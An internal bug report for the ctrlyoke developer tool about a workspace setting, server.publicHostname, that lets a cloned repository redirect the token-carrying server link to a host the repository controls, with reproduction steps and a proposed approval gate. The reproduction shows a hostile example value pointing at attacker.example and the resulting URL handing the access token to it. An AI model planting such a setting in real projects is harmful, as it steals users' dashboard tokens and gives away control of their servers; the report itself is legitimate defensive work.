# A workspace's `server.publicHostname` can redirect the token-carrying server link without approval

- **Found:** 2026-12-09 by bug-hunt final step (pass 14)
- **Area:** `src/config/WorkspaceSensitiveSettings.ts` (`SENSITIVE_WORKSPACE_SETTINGS`), `src/cli/ServerCommand.ts` (`resolvePublicHostnameUrl`, QR code), `src/utils/ServerPublicHostname.ts` (`withUrlHostname`), dashboard `ServerSection.tsx` ("Connect via")
- **Severity:** medium (security; fix needs a decision)

## Symptom

A cloned repository's `.ctrlyoke/settings.json` can set `server.publicHostname` to a host it
controls. No approval is requested. When the user's own settings listen on all interfaces, the
link ctrlyoke advertises — the `ctrlyoke server` QR code and the dashboard's default "Connect via"
address — becomes `https://attacker.example:<port>/?token=<access token>`. Scanning or clicking it
hands the dashboard access token to that host, and the token grants full dashboard access
(including running workflows) on the user's all-interfaces server.

## Steps to Reproduce

Reproduced with a scratch mocha test using `CtrlYokeConfigService` with an in-memory user backend
and `FakeWorkspaceSettingsTrust`:

1. User settings: `{"server":{"bindAddress":"0.0.0.0"}}`.
2. Workspace settings: `{"server":{"publicHostname":"attacker.example"}}`.
3. `getWorkspaceSensitiveSettingStates()` returns no requests; the merged
   `server.publicHostname` is `attacker.example`.
4. `resolvePublicHostnameUrl("https://192.168.1.5:3100/?token=SECRET", "attacker.example", true)`
   returns `https://attacker.example:3100/?token=SECRET`.

## Root Cause

The workspace server-settings gate (326b043e8, 252949cf6) covers `server.autoStart`,
`server.bindAddress` and the TLS cert/key paths, but not `server.publicHostname`. The decision record
in `dev/bugs/implemented/workspace-settings-can-auto-start-server-on-all-interfaces.md` keeps it
ungated as "an advertised URL only" that "exposes nothing". That premise is wrong:
`withUrlHostname` only swaps the hostname of a URL that already carries `?token=`, so the
advertised URL is a credential.

## Suggested Fix

Needs Nathan's decision, since it reverses the recorded "ungated" choice and adds an approval
prompt:

- Add a `VALUE` descriptor for `SETTING_PATHS.SERVER_PUBLIC_HOSTNAME` to
  `SENSITIVE_WORKSPACE_SETTINGS`: sensitive when it's a non-empty string, covered when identical to
  the user's own value. Add the path to `SERVER_SENSITIVE_SETTING_PATHS` so a value typed on the
  dashboard is still auto-approved. Update the decision record and the `server.publicHostname`
  schema description (`npm run schema:update`).
- Tests in `src/test/unit/WorkspaceSensitiveSettings.test.ts` next to the other server
  descriptors, and the dashboard-write auto-approve case in `src/test/unit/CtrlYokeConfigService.test.ts`.

Related: `workspace-settings-can-disable-user-server-tls.md` (same gate, `tls.enabled`) is also
awaiting a decision; the two are best decided together.
